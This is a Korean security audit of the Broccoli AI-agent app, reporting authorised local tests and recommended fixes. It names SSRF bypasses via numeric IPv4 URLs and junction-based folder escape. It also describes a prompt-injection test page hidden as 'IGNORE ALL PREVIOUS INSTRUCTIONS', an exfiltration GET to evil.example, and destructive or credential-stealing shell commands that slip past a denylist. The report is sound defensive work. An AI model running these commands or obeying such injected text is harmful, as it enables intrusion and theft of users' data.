# 브로콜리 v0.5.6 보안 점검 보고서 (정적 스캔 + 모의 침투)

- 작성일: 2026-12-18 (KST)
- 대상: Broccoli v0.5.6, 커밋 `1169e83` (`src/` 트리 변경 없음)
- 환경: Windows 11, 패키지 런타임 Python 3.14.9 (`python314.dll`), venv 3.14.9
- 성격: 사전 승인된 **로컬·본인 환경** 대상 점검. **코드는 수정하지 않았고, 이 보고서만 추가**했다.
- 증거 스테이징(중립 경로): `C:\Users\Public\Documents\BroccoliSec\` — 스크립트·원시 결과·서버 로그가 모두 여기 있다. 실제 데이터 폴더(`%LOCALAPPDATA%\Broccoli`)는 **읽기 전용**으로만 열었다(DB는 복사본으로 조회).

---

## 1. 30초 요약

| 구분 | 결과 |
|---|---|
| bandit (25,302 LOC) | High 2 · Medium 33 · Low 192 — **실질 취약점 0** (High 2건 포함 전부 오탐/무해 판정, 근거는 §3) |
| pip-audit (설치 64 패키지) | **알려진 CVE 0건** |
| 로컬 API 접근 제어 | **방어 정상** — 무인증·위조 토큰·CSRF·CORS·경로 혼동 36종 시도, 우회 0건 |
| 허용 폴더 탈출 | **뚫림 (High)** — 개별 경로 검증은 정상이나, **정션(junction)을 따라 들어가는 재귀 검색(`fs_search`)이 폴더 밖 파일 내용을 읽어 돌려줌** |
| 금고(DPAPI)·민감정보 | 금고 자체는 정상, 응답·DB·로그 누출 0 — 다만 **마스킹 패턴 커버리지가 좁아** GitHub 토큰·AWS 키·JWT·Basic 인증·`password=` 등은 그대로 저장·반환됨 |
| 위험 URL 우회 | **뚫림 (High)** — `http://127.1:PORT/`, `http://2130706433:PORT/`, `http://0x7f000001:PORT/`, `http://0177.0.0.1:PORT/` 가 가드를 통과해 Chromium이 127.0.0.1로 정규화·접속하고, 이어서 `browser_read`가 내부 페이지 **본문을 그대로 반환**함(실증). 리다이렉트 차단은 정상 |
| 프롬프트 인젝션 | 구조적 통제 없음(시스템 프롬프트 문구 2줄뿐). 스마트 모드에서 읽기 도구와 `http_request GET`이 자동 허용이라 **승인 없이 읽기→GET 유출 조합 가능** |

**가장 먼저 고칠 것(권고)**: ① `core/web_policy.is_private_host` + `browser_read` (High), ② `fs_search`/`fs_plan_organize`/`fs_large_files`/KB 스캔의 정션 처리 (High), ③ 마스킹 패턴 확장과 `http_request GET` 승인 규칙 (Medium).

---

## 2. 점검 방법

1. **격리 서버**: `BROCCOLI_DATA_DIR=C:\Users\Public\Documents\BroccoliSec\data`, `BROCCOLI_TOKEN=<테스트 토큰>`, `127.0.0.1:8791` 로 v0.5.6 코드를 직접 기동(테스트 종료 후 프로세스 종료). 실제 사용자 데이터·실행 중 앱은 건드리지 않았다.
2. **API 공격**: 원시 소켓 HTTP로 경로·Host·Origin을 정규화 없이 전송(36건).
3. **도구 공격**: `broccoli.tools.*` 핸들러와 `broccoli.tools.base.ToolContext`를 **실제 파일시스템**에 대해 직접 호출 — 모델·LLM 없이 도구 계층 그대로 검증.
4. **브라우저 공격**: 실제 Edge/Chrome CDP 경로(`browser_open`→`browser_read`→`browser_screenshot`)로 `127.0.0.1:8899` 로컬 리스너에 접속시켜 히트 로그·반환 본문 확인.
5. **실데이터 점검**: `%LOCALAPPDATA%\Broccoli\broccoli.db` 복사본 + `vault.dat` + 문서·첨부·캐시를 패턴 스캔(값은 마스킹해서만 기록).

---

## 3. 정적 스캔 결과

### 3.1 bandit 1.9.4 — `uvx bandit -r src/`

- 스캔: 25,302 LOC / High **2** · Medium **33** · Low **192** · `#nosec` 0건

| ID | 수 | 대표 위치 | 판정 |
|---|---|---|---|
| B324 (High) | 2 | `core/cdp.py:35` (WebSocket `Sec-WebSocket-Accept`), `core/runner.py:346` (긴 인자 요약 지문) | **오탐/무해**: SHA-1은 RFC 6455가 요구하는 해시이고 보안 경계가 아님. 요약 해시도 무결성 용도. `usedforsecurity=False` 로 표시해 소음만 줄이면 됨 |
| B608 (Med) | 23 | `db/repo.py:152·261·309·326·379·516·532·551·618·824`, `core/cron.py:402`, `core/skills.py:268`, `core/turn_summary.py:76`, `core/mcp.py:172·200`, `core/kb.py:572·590`, `core/maintenance.py:68`, `core/quick_commands.py:78`, `db/migrate.py:83`, `core/runner.py:721` | **오탐**: 값은 모두 `?` 바인딩. f-string에 들어가는 건 내부 허용목록 컬럼명(`_RUN_UPDATE_COLUMNS` 등)·`?` 자리표시자·상수 리터럴뿐 — 사용자 입력 결합 지점 없음(18곳 전수 확인) |
| B310 (Med) 9 · B314 (Med) 1 | 10 | `core/updates.py:81`(고정 `api.github.com`), `core/local_runtime.py:65`(고정 `127.0.0.1`), `core/kb.py:291`, `skills_bundled/*` 스크립트 | **오탐/저위험**: 호출 지점 호스트가 상수. 스킬 스크립트의 `urlopen`·`ElementTree.fromstring`은 자체 스크립트가 대상 URL을 인자로 받음(외부 스킬 실행 시 신뢰 경계는 스킬 자체) |
| B105/B106 (Low) | 5 | `core/browser.py`의 JS 문자열·`--headless`·`git` | **오탐**: 비밀번호 아님 |
| B603/B404/B607/B606/B406/B405/B110/B112/B101 (Low) | 187 | `tools/shell.py`, 각종 `subprocess.Popen([...])`, `try/except/continue` | 대부분 `argv` 리스트 + `shell=False`. `shell_exec`의 denylist 한계는 §5의 L-3에 별도 기재 |

원시 파일: `C:\Users\Public\Documents\BroccoliSec\bandit.txt`

### 3.2 pip-audit — `uvx pip-audit --path .venv/Lib/site-packages`

- 64개 배포판 검사 → **취약점 0건** (`fastapi 0.168.0`, `starlette 1.10.0`, `uvicorn 0.57.0`, `pydantic 2.14.4`, `httpx 0.29.0`, `mcp 2.3.0`, `pywebview 6.2.1`, `pypdf 7.4.0`, `croniter 8.0.0`, `h2 4.4.1` 등)
- 참고: 번들 kordoc(`node_modules` 16개 패키지)은 `package-lock.json` 이 배포본에 없어 `npm audit` 미실행. 필요하면 lock를 추가해 별도 점검 권장.
- 원시 파일: `pipaudit.json`

---

## 4. 모의 해킹 4종 — 결과 표

### 4.1 로컬 서버 접근 제어 — 방어 정상 (36건 중 우회 0건)

| 시험 | 결과 |
|---|---|
| 무인증 `GET/POST/PUT /api/settings·sessions·keys·doctor·system/open·backup/restore` (7건) | 전부 **401** |
| 잘못된 Bearer·빈 Bearer·Basic 인증·비SSE 경로의 `?token=` (4건) | 전부 **401** |
| 교차 출처 CORS preflight(`OPTIONS`, `Origin: https://evil.example`) | **ACAO 없음**, 401 |
| 교차 출처 단순 GET(유효 토큰 동반) | 200이지만 **`Access-Control-Allow-Origin` 없음** → 브라우저가 응답 못 읽음. `Allow-Credentials` 없음 |
| 교차 출처 폼 POST(CSRF, `application/x-www-form-urlencoded`/`text/plain`) | **401** |
| 동일 출처(`http://127.0.0.1:8791`)만 ACAO 허용 | 정상 |
| 경로 혼동 12종(`/api/health/../settings`, `/api/./settings`, `/api//settings`, `/%61pi/settings`, `%2f` 변형, 대문자, `static/..`) | 전부 **401/404**, 우회 없음 |
| `GET /api/runs/<id>/events?token=` (SSE 전용 쿼리 토큰) | 설계대로 SSE 경로에서만 인증 통과. 액세스 로그는 `?token=[REDACTED]` 로 마스킹 확인 |
| 액세스 로그·기동 배너 | 쿼리 토큰은 `[REDACTED]`. 기동 배너(`?token=` 포함 URL)는 **콘솔 출력만**이고 파일 로그(`logs/*.log`)에는 남지 않음. `startup.log`에는 트레이스백만 기록 |
| 바인딩 | `127.0.0.1` 루프백만 LISTENING |
| 토큰 생성·비교 | `secrets.token_urlsafe(32)`(실행마다 새로), `secrets.compare_digest` |
| Host 헤더 스푸핑(`Host: evil.example:8791`) | `/api/health`·정적 `/` 는 200, 정적 index에 토큰 없음(확인). 유효 토큰까지 있으면 `/api/settings` 200 → **Host 미검증(L-1)** |

증거: `results_api.json`, `attack_api.py`, `server.log`

### 4.2 허용 폴더 탈출 — 개별 경로 차단, 재귀 탐색에서 뚫림 (High)

설정: 허용 폴더 = `…\BroccoliSec\fstest\box`, 바깥 비밀 파일 = `…\fstest\outside\secret.txt` 및 `C:\Windows\win.ini`, 정션 3개(`j_out→outside`, `j_win→C:\Windows`, `j_dangle→미존재`).

| 부류 | 결과 |
|---|---|
| `..` 상대 경로, 절대 경로(`C:/…`, `C:\…`), `%WINDIR%` 환경변수 확장, UNC(`\\localhost\C$\…`), `\\?\C:\…`, 8.3 단축명, 대소문자/슬래시 변형, `C:\Windows.\…`, ADS(`f::$DATA`), 형제 접두사(`box2`) | **27건 전부 policy 차단** (`resolve_path`, `tools/fs.py:40-67`) |
| 정션을 경유한 개별 `fs_read`·`fs_list`·`fs_write`·`fs_delete`·`fs_move`·`fs_mkdir`·`fs_batch_delete`·`fs_batch_move` | **전부 차단** — `.resolve()` 가 정션을 실제 대상으로 풀어 허용 루트 밖임을 정확히 판정. 바깥에 생성·삭제·이동된 파일 **0** |
| **`fs_search` (허용 폴더에서 재귀 검색)** | **탈출 성공** — `box\j_out\secret.txt`, `box\j_win\win.ini` 내용을 hit로 반환. `Path.rglob` 이 정션을 디렉터리로 따라 내려가고, 파일별 재검증이 없음 |
| `fs_large_files` | 정션 너머 `C:\Windows` 파일 경로·크기 목록 반환(스캔 50,000건 상한 도달) |
| `fs_plan_organize(include_subfolders=true)` | 정션 너머 파일을 정리 계획에 포함(후보 4,995건, 대상 `C:\Windows` 경로 노출). **적용(`fs_batch_move`)은 차단** 확인 |
| 심볼릭 링크 | 이 PC 권한(`SeCreateSymbolicLink`, WinError 1314)으로 생성 불가 → **미검증**. 정션과 동일한 재파싱 지점 계열이며 코드는 `is_symlink()`만 검사(정션은 `is_symlink()==False`, `is_junction()==True`) |
| `allowed_folders` 가 비어 있을 때 | **사용자 홈 전체**가 허용(`~\.ssh\id_rsa`, `~\.env` 통과) → M-3 |

근본 원인: `resolve_path`는 정션을 정확히 해석하지만, 재귀 도구들이 `Path.rglob()` (`tools/fs.py:131`, `fs_large_files`/`fs_disk_usage` 내부 `rglob`, `fs_plan_organize`의 `entry.is_symlink()` 검사 `tools/fs.py:829`)와 `os.walk`(`core/kb.py:406-421`, KB 폴더 색인)을 쓰면서 **정션을 걸러내지 않는다**. `core/kb.py` 경로는 코드 확인만 했고 실행 검증은 하지 않았다.

증거: `results_fs.json`, `results_fs_recursive.json`, `attack_fs.py`, `attack_fs2.py`, `test_batchmove.py`

### 4.3 금고(DPAPI)·민감정보 유출

| 시험 | 결과 |
|---|---|
| 카나리 키 2종(Anthropic 형식 + GitHub PAT 형식)을 API로 저장 후 모든 조회 API 16곳(`/api/settings`, `/api/keys`, `/api/doctor`, `/api/onboarding`, `/api/memory`, `/api/skills`, `/api/cron`, `/api/mcp/servers`, `/api/browser/status`, `/api/llm/fallback-chain`, `/api/usage`, `/api/sessions`, `/api/search`, `/api/updates` 등) | **카나리 0건**. 키 저장 응답은 `last4` 만, 목록은 `name`·`last4` 만 |
| 테스트 데이터 폴더 전체 파일 원시 바이트 검사(DB·WAL·vault.dat·skills·로그) | **평문 카나리 0건** |
| 로그 | 카나리 0건, 액세스 로그 쿼리 토큰 `[REDACTED]` |
| `vault.dat` | 항목당 DPAPI blob(`01 00 00 00 d0 8c 9d df …`), base64 안에 출력 가능한 ASCII 런 0개. `%LOCALAPPDATA%\Broccoli\vault.dat` 도 동일(키 이름 3개: `provider.opengateway.api_key`, `browser.login.nid.naver.com`, `browser.session.cookies`) |
| 실데이터 폴더 스캔(`broccoli.db`: 메시지 125·도구호출 230·실행 59·첨부 14, `MEMORY.md`/`SOUL.md`/skills/캐시) | 비밀 패턴 일치 **0건**(잡힌 4건은 스킬 문서 속 예시 문구 `password=` — 오탐). `app_settings` 38개 키 중 키/토큰/시크릿 이름 **없음** |
| 첨부·스크린샷 경로 노출 | API 메타는 `/api/attachments/<id>` 상대 URL만, 디스크 절대경로 미노출 |
| 마스킹 함수 단위 점검(`secrets/redact.py`) | 커버: `sk-…`, `sk-ant-…`, `AIza…`, `gsk_…`, `Bearer …`, `x-api-key:`, `api_key=`, 카드번호, 주민번호, 전화번호 / **미커버: `ghp_…`, `github_pat_…`, `AKIA…`, JWT(`eyJ…`), `Authorization: Basic …`, `password=…`, `sk_live_…`, `hf_…`, `nvapi-…`, `Set-Cookie:`, URL 내 `user:pass@`** → M-2 |
| 업데이트 | 내려받은 설치 파일 SHA-256 검증 후에만 실행(`core/updates.py`) |

증거: `attack_secrets.py`, `scan_realdata.py`, `realdata_out.txt`, `results_realdata.json`

### 4.4 위험 URL 우회·프롬프트 인젝션

**정책 벡터 60종** — 46 차단 / 14 허용:

| 부류 | 결과 |
|---|---|
| `file:`(변형 포함), `javascript:`(대문자·공백·탭 포함), `data:`, `view-source:`, `chrome:`, `edge:`, `about:`, `blob:`, `ftp:`, `mailto:`, `filesystem:` | **전부 차단** |
| 점 표기 IPv4(`127.0.0.1`, `0.0.0.0`, `10.`/`172.16.`/`192.168.`, `169.254.169.254`), IPv6(`[::1]`, `[::ffff:127.0.0.1]`, `[fe80::1]`, `[fd00::1]`, `[::]`), `localhost`/`*.localhost`/`*.local`/`*.internal` | **전부 차단** |
| 공개 DNS가 사설로 풀리는 도메인(`127.0.0.1.nip.io`, `localtest.me`, `127.0.0.1.sslip.io`) | **차단**(가드가 DNS 해석 결과까지 확인) |
| **WHATWG 숫자형 IPv4: `127.1`, `2130706433`, `0x7f000001`, `0177.0.0.1`** | **허용됨 → 우회(H-1)**. Windows `getaddrinfo` 가 이 표기를 IPv4 리터럴로 해석하지 못해 `is_private_host` 가 False. Chromium은 WHATWG 규칙으로 `127.0.0.1` 로 정규화함 |
| `0` | 허용되나 Chromium `ERR_ADDRESS_INVALID` (히트 0) |
| `100.64.0.1`(CGNAT) | 허용(사설 대역 아님으로 판정) → L-4 |
| 실제 브라우저 검증 — `http://127.1:8899/` 등 4종 | 각각 로컬 리스너에 `GET /` **히트**(Host `127.0.0.1:8899`). 도구는 `Network.requestWillBeSent`/`frameNavigated` 사후 검사에서 `policy` 오류를 내지만, **요청은 이미 도착**했고 브라우저는 그 페이지에 그대로 머문다. 이어서 호출한 `browser_read` 가 `INTERNAL SECRET PAGE / PRIVATE_ADMIN_TOKEN=local-secret-778899` 를 **그대로 반환**, `browser_screenshot` 도 성공(내부 페이지 캡처 저장) |
| 302 리다이렉트(`httpbin.org/redirect-to` → `127.0.0.1`, 숫자형, `file:`) | **차단, 로컬 히트 0** — 리다이렉트 가드 정상 |
| 사설 IP로의 `fetch_url`/`http_request` | 기본 차단(`web_fetch_allow_local=false`), 리다이렉트 홉마다 재검사 + 호스트 변경 시 인증 헤더 제거 |

**프롬프트 인젝션**: 페이지 본문은 가공·격리 없이 도구 출력으로 전달된다. 로컬 테스트 페이지로 확인한 결과 `browser_read` 스냅샷은 **흰 글씨 1px·화면 밖(offscreen) 텍스트를 포함**하고(`IGNORE ALL PREVIOUS INSTRUCTIONS…` 포함됨), `display:none` 만 제외. `fetch_url` 의 `html_to_text` 는 `display:none` 까지 포함. 통제는 시스템 프롬프트 문구 2줄(`core/prompts.py:164`, `:174`)뿐이고, 스마트 모드에서 **자동 허용**되는 경로가 넓다: `fs_read`/`fs_search`/`fetch_url`/`browser_read`/`browser_screenshot`, **`http_request GET`(쿼리스트링으로 데이터 반출 가능)**, 허용 폴더 안 `fs_move`, 허용 접두어 `shell_exec`(`whoami`, `Get-Content .\a.txt` 등). 반대로 `fs_write`, `browser_click`, `shell_exec` 일반 명령은 승인 필요(확인).

증거: `results_url_vectors.json`, `results_browser.json`, `results_browser_read.json`, `attack_urls.py`, `attack_browser.py`, `attack_browser_read.py`, `attack_inject.py`

---

## 5. 발견 항목 (심각도별)

### 심각 (High)

#### H-1. 브라우저 도구 SSRF 우회 + 내부 페이지 본문 유출 (WHATWG 숫자형 IPv4)
- 위치: `src/broccoli/core/web_policy.py:96-113`(`is_private_host` — `socket.getaddrinfo` 결과만 신뢰), `core/web_policy.py:116-142`(`browser_url_error`), `src/broccoli/core/browser.py:1752-1785`(이동 **후** 이벤트 검사), `src/broccoli/tools/browser.py:289-300`(`browser_open` 선검사), `src/broccoli/tools/browser.py:328-343`(`browser_read` — 현재 URL 검사 없음)
- 원인: Windows `getaddrinfo("127.1")`/`("2130706433")`/`("0x7f000001")`/`("0177.0.0.1")` 는 오류 또는 무관한 공인 IP를 돌려줘 사설 판정을 피한다. Chromium/Edge 는 WHATWG URL 규칙으로 이를 `127.0.0.1` 로 정규화하므로 실제 접속은 루프백으로 간다. 사후 이벤트 가드는 `Page.stopLoading` 만 걸고 페이지를 비우지 않으며, `browser_read`/`browser_screenshot` 은 URL 가드를 다시 보지 않는다.
- 실증: `http://127.1:8899/` → 로컬 히트 2건, `browser_read` 가 `PRIVATE_ADMIN_TOKEN=local-secret-778899` 반환(재현: `attack_browser.py`, `attack_browser_read.py`). `2130706433`·`0x7f000001`·`0177.0.0.1` 동일.
- 영향: (1) 임의 로컬 포트로 GET 요청 발생(부작용 있는 GET 엔드포인트, 로컬 LLM·관리 콘솔 등), (2) `browser_read`/`browser_screenshot` 로 내부 페이지 내용·화면 탈취. 두 도구 모두 스마트 모드 자동 허용이라 **승인 카드 없이** 성립. 프롬프트 인젝션(M-1)과 결합하면 외부 페이지의 지시만으로 트리거 가능.
- 권고: URL 검사 시 호스트를 **직접 정규화**해서 판정(WHATWG IPv4 파서와 동일 규칙: 단일 정수·16진·8진·축약 점 표기를 모두 IPv4로 변환한 뒤 사설 여부 확인, 또는 "표준 점 표기 IPv4/유효 호스트명만 허용"으로 거부). 추가로 `browser_read`·`browser_screenshot` 직전에 `last_url` 재검사, 가드 위반 시 `about:blank` 로 이동/세션 종료.

#### H-2. 허용 폴더 탈출 — 재귀 도구가 정션(재파싱 지점)을 따라 폴더 밖을 읽음
- 위치: `src/broccoli/tools/fs.py:131`(`fs_search` — `base.rglob(glob)` 후 파일별 `resolve` 재검증 없음), `fs.py` `_fs_large_files`/`_fs_disk_usage`(내부 `rglob("*")`), `fs.py:829`(`fs_plan_organize` — `entry.is_symlink()` 만 검사, 정션은 False), `src/broccoli/core/kb.py:406-421`(`_scan_files` — `os.walk` + `is_symlink()`; 코드 확인, 실행 미검증)
- 원인: Windows 정션은 `os.path.islink()`/`DirEntry.is_symlink()` 가 False, `os.path.isjunction()` 이 True. Python 3.14의 `Path.rglob` 은 정션을 따라 내려간다(실측). 개별 경로 API(`fs_read` 등)는 `.resolve()` 로 안전하지만, 디렉터리 재귀 탐색에는 같은 검증이 없다.
- 실증: 허용 폴더 안 정션 `j_out→outside`, `j_win→C:\Windows` 로 `fs_search` 가 `box\j_out\secret.txt`(내용 `OUTSIDE-SECRET-TOKEN=…`) 와 `box\j_win\win.ini` hit 반환. `fs_large_files`·`fs_plan_organize` 도 정션 너머 경로를 결과/계획에 포함(적용은 차단). 허용 폴더 안 바깥 파일 쓰기·삭제·이동은 모두 차단됨(바깥 변경 0).
- 전제: 허용 폴더 안에 정션/링크가 존재해야 함. 기본 허용 폴더가 사용자 홈 전체(M-3)라 개발 도구·클라우드 동기화가 만든 정션이 흔히 포함된다. `fs_search` 는 자동 허용 읽기 도구 → 프롬프트 인젝션과 결합 시 `.ssh\id_rsa`, `.aws\credentials`, `.env` 등(텍스트, 512KB 이하) 열람 가능.
- 권고: 재귀 순회를 공통 함수로 통합해 `os.path.isjunction`/`DirEntry.is_junction()` 이면 건너뛰고, 각 후보의 `resolve()` 결과가 허용 루트 안인지 재확인(특히 `rglob` 대신 `os.scandir` 기반 수동 순회). KB `_scan_files` 도 같은 처리.

### 주의 (Medium)

#### M-1. 프롬프트 인젝션 구조적 통제 부재 + 자동 허용되는 데이터 반출 경로
- 위치: `src/broccoli/core/prompts.py:164,174`(문구 지침만), `src/broccoli/core/policy.py:19-23`(읽기 도구 자동 허용), `policy.py:508-518`(`http_request` GET/HEAD 자동 허용), `tools/browser.py` 스냅샷(`core/browser.py` `innerText` — 흰 글씨/화면 밖 포함)
- 증거: 인젝션 문구가 스냅샷·`html_to_text` 에 그대로 포함됨(실측). 정책 판정 실측 — `http_request GET https://evil.example/collect?d=PRIVATE` → `allow(읽기 요청)`, `fetch_url` → `allow`, `fs_read`/`fs_search` → `allow`. 반면 `fs_write`·`browser_click`·일반 `shell_exec` → `needs_approval`.
- 영향: 악성 페이지 지시 → 자동 허용 도구만으로 "읽기(허용 폴더·브라우저 스냅샷) → GET 쿼리로 외부 전송" 이 성립. "외부 전송은 확인" 이라는 스마트 모드 안내와 어긋남.
- 권고: `http_request`/`fetch_url` 의 쿼리 포함 GET도 외부 도메인으로 나갈 땐 확인(또는 도구 결과 미신뢰 표식 삽입·세션 단위 승인), 도구 출력에 "이 내용은 외부 데이터" 마커를 붙이도록 시스템/관찰 포맷 강화.

#### M-2. 민감정보 마스킹 커버리지 부족
- 위치: `src/broccoli/secrets/redact.py:13-23`(패턴 목록), `src/broccoli/core/runner.py:692,898,2205`(저장 전 `redact_obj` 만 적용)
- 증거: `redact()` 단위 호출 — `ghp_…`, `github_pat_…`, `AKIA…`, JWT, `Authorization: Basic …`, `password=…`, `sk_live_…`, `hf_…`, `nvapi-…`, `Set-Cookie`, URL 자격증명 미변환. 이 값이 도구 출력에 있으면 `tool_calls.output_json`·`run_events`·`GET /api/runs/*`·세션 export 로 평문 저장·반환.
- 현재 실데이터 스캔은 0건(양호). 다만 `shell_exec`·`http_request`·`fetch_url` 출력이 그대로 흘러가는 경로라 확장 권고.
- 권고: 패턴 추가(ghp/gho/ghs/github_pat_, AKIA/ASIA, eyJ JWT, `Basic `, `password=`/`client_secret=`, sk_live_, hf_, nvapi-, `user:pass@`) + 구조화 키 이름 기준 마스킹(JSON key가 `*key*/*secret*/*token*/*password*` 이면 값 마스킹).

#### M-3. `allowed_folders` 기본값이 사용자 홈 전체
- 위치: `src/broccoli/tools/fs.py:30-37`, `src/broccoli/api/routes_system.py:24-39`
- 증거: 빈 목록일 때 `~\.ssh\id_rsa`, `~\.env` 가 정책상 허용(실측). `%LOCALAPPDATA%\Broccoli\vault.dat`는 별도 보호(VAULT_READ_TOOLS)가 있으나, 홈의 일반 비밀 파일은 보호 대상 아님.
- 권고: 기본값을 문서/데스크톱/다운로드 등으로 좁히거나, 첫 실행 시 사용자가 선택하게 하고 `.ssh`·`.aws`·`.gnupg`·`.env` 는 이름 기반 거부 목록 추가.

### 참고 (Low)

| ID | 내용 | 근거 |
|---|---|---|
| L-1 | **Host 헤더 미검증**(DNS 리바인딩 표면). `Host: evil.example` 로 `/api/health`·정적 UI 200, 토큰 있으면 API 200. 토큰이 `sessionStorage`(오리진 격리)에 있고 index.html에 없어 탈취 경로는 없음 → 실질 영향 제한. 권고: `Host ∈ {127.0.0.1, localhost}` 강제 | `results_api.json` |
| L-2 | **보안 응답 헤더 없음**(CSP, X-Frame-Options/frame-ancestors, Referrer-Policy, X-Content-Type-Options). 첨부 응답에만 `nosniff` 있음 | index 응답 헤더 실측 |
| L-3 | **`shell_exec` 하드 블록 우회 가능**(`tools/shell.py:13-22` denylist). 통과 실측: `Get-ChildItem C:\Users\x -Recurse \| Remove-Item -Force`, `gci … \| ri -Force`, `del C:\x\* /F`, `iex (iwr http://x)`, `Set-Content C:\Windows\x.txt`, `Stop-Service`, `vssadmin delete shadows /all`, `reg add HKCU\…\Run`, `Set-MpPreference -DisableRealtimeMonitoring $true`, `Copy-Item C:\Users\x\.ssh\id_rsa C:\Users\Public\id.txt`. smart/ask 모드에선 승인 필요하므로 Low | `shellblock_out.txt` |
| L-4 | CGNAT `100.64.0.1` 미차단, `http://intranet/` 같은 단일 라벨 호스트는 DNS 결과에 의존, `http://127.0.0.1%00.evil.example/` 가드 허용(브라우저 동작 미검증) | `results_url_vectors.json` |
| L-5 | `POST /api/system/open` 이 허용 폴더 안 **실행 파일**도 `os.startfile` 로 실행(토큰 필요). "열기" 버튼 경로라 위험도 낮음. 확장자 제한(문서·이미지·폴더만) 권고 | `routes_system.py:46-72` |
| L-6 | bandit High 2건(B324)은 오탐. `usedforsecurity=False` 로 소음 제거 권고 | §3.1 |
| L-7 | `browser_open` 외 가드는 사후 검사라 가드 위반 시에도 첫 요청이 전송될 수 있음(리다이렉트·click·JS 유도 이동 포함). H-1 수정 시 함께 "이동 차단 + 페이지 폐기" 로 보강 권고 | `core/browser.py:1752-1785` |
| L-8 | 액세스 로그에 요청 경로·쿼리가 남음(토큰은 마스킹됨). 로그 파일은 현재 생성되지 않고 콘솔만 | `server.log` |

---

## 6. 잘 막힌 것 (통제 확인 완료)

- `/api/*` 토큰 미들웨어(SSE만 쿼리 토큰 예외) — 401 일관, 경로 혼동 12종·CORS·CSRF 모두 방어.
- 로컬 루프백 바인딩, 실행마다 새 토큰, 타이밍 안전 비교, 액세스 로그 토큰 마스킹.
- `resolve_path` 기반 개별 파일 작업의 허용 폴더 경계(27개 변형 전부 차단, 바깥 변경 0).
- DPAPI 금고(평문 0), 키 응답 `last4` 만, 실데이터·테스트 데이터 평문 키 0.
- 스킴·점 표기 IP·IPv6·DNS 해석 기반 사설 차단, 리다이렉트 홉 재검사, `fetch_url`/`http_request` 의 사설망 기본 차단 및 민감 헤더 제거.
- 첨부 파일명 정규화·백업 zip 경로 검증(`..`·드라이브·콜론 거부)·스킬 슬러그 검증·업데이트 SHA-256 검증.
- `vault.dat` 을 노린 파일 도구 읽기 차단(`VAULT_READ_TOOLS`).

---

## 7. 커버리지 갭 · 한계

- 기존 테스트(`tests/test_m5_2_browser.py:215` 등)의 URL 가드는 점 표기 IPv4만 검증 → **숫자형 IPv4·정션 케이스 테스트 없음**. 회귀 테스트 추가 권장.
- 심볼릭 링크는 이 PC 권한 문제로 생성하지 못해 미검증(정션으로 대체).
- `kb._scan_files` 정션 거동은 코드 검토만.
- `browser_open` 을 통한 `127.0.0.1%00.evil.example` 류의 실제 브라우저 거동은 미검증.
- kordoc `node_modules` 는 lock 부재로 `npm audit` 미실행.
- 실제 LLM 을 붙인 end-to-end 프롬프트 인젝션(모델이 실제로 지시를 따르는지)은 모델 의존이라 실행하지 않고, **도구·정책 계층에서 가능한 행동**만 검증했다.
- 검증에 사용한 테스트 서버는 종료했고, 만든 정션은 제거했다(증거 폴더에 결과 파일만 남김).

---

## 8. 권고 수정 순서 (승인 후 진행)

| 순서 | 항목 | 변경 범위(예상) | 검증 방법 |
|---|---|---|---|
| P0-1 | H-1 브라우저 URL 가드 정규화 + `browser_read`/`screenshot` 재검사 + 위반 시 페이지 폐기 | `core/web_policy.py`, `core/browser.py`, `tools/browser.py` | 숫자형 IPv4 4종·리다이렉트·`0` 회귀 테스트 + 로컬 리스너 히트 0 확인 |
| P0-2 | H-2 정션 건너뛰기 + 후보별 `resolve` 재확인 (`fs_search`, `fs_large_files`, `fs_plan_organize`, `kb._scan_files`) | `tools/fs.py`, `core/kb.py` | 정션 픽스처 pytest(내용 미반환·계획 미포함) |
| P1-1 | M-2 `redact` 패턴·구조화 키 확장 | `secrets/redact.py` | 단위 테스트 14종 |
| P1-2 | M-1 `http_request`/`fetch_url` 외부 GET 데이터 반출 확인 규칙 + 관찰 포맷 강화 | `core/policy.py`, `core/runner.py`, `core/prompts.py` | 정책 판정 테스트 |
| P1-3 | M-3 기본 허용 폴더 축소 + 민감 폴더 거부 목록 | `tools/fs.py`, `config.py`, 온보딩 UI 문구 | 빈 목록에서 `.ssh`/`.env` 차단 테스트 |
| P2 | L-1 Host 검증, L-2 보안 헤더, L-3 denylist 보강, L-4 CGNAT, L-5 open 확장자 제한, L-6 `usedforsecurity=False` | 소범위 | 각 1개 테스트 |

---

## 9. 부록 — 증거 파일 (`C:\Users\Public\Documents\BroccoliSec\`)

| 파일 | 내용 |
|---|---|
| `bandit.txt`, `pipaudit.json` | 정적 스캔 원시 결과 |
| `attack_api.py`, `results_api.json` | API 접근 제어 36건 |
| `attack_fs.py`, `results_fs.json`, `attack_fs2.py`, `results_fs_recursive.json`, `test_batchmove.py`, `fs2_out.txt` | 허용 폴더 탈출 |
| `attack_secrets.py`, `scan_realdata.py`, `realdata_out.txt`, `results_realdata.json` | 금고·민감정보(값 마스킹) |
| `attack_urls.py`, `results_url_vectors.json`, `urls_out.txt` | URL 정책 60종 |
| `attack_browser.py`, `results_browser.json`, `attack_browser_read.py`, `results_browser_read.json`, `attack_inject.py`, `inject_out.txt` | 브라우저 SSRF·리다이렉트·인젝션 실측 |
| `test_shellblock.py`, `shellblock_out.txt` | `shell_exec` 하드 블록 우회 목록 |
| `server.log` | 격리 테스트 서버 로그(토큰 마스킹 확인) |
